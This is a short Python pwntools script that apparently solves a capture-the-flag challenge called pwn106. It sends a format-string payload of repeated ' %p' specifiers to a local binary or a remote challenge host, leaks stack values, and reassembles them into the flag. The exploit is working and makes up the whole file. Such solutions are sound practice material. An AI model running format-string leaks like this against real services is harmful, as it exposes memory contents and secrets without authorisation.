from pwn import *
import sys

fileName = "./pwn106-user-1644300441063.pwn106-user"
e = ELF(fileName)
context.arch = "amd64"
# i386


# libc = ELF('./libc.so.6')

# shell = asm(shellcraft.sh())
# pop_rdi = next(e.search(asm('pop rdi; ret')))
# pop_rsi = next(e.search(asm('pop rsi; ret')))
# ret = next(e.search(asm('ret')))
# context.log_level = 'DEBUG'


if "r" in sys.argv:
    p = remote("10.113.140.69", 9006)
else:
    p = process(fileName)


if "d" in sys.argv:
    gdb.attach(
        p,
        """
        b *main
    """,
    )
    pause()


res = []
payload = b" %p" * 12

p.sendline(payload)


p.recvuntil(b"Thanks ")
out_put = p.recvline().strip()
value = out_put.split()


flag = b""
for i in value[5:11]:
    number = int(i, 16)
    flag += number.to_bytes(8, byteorder="little")

print(flag.rstrip(b"\x00").decode())

print(flag)


p.interactive()
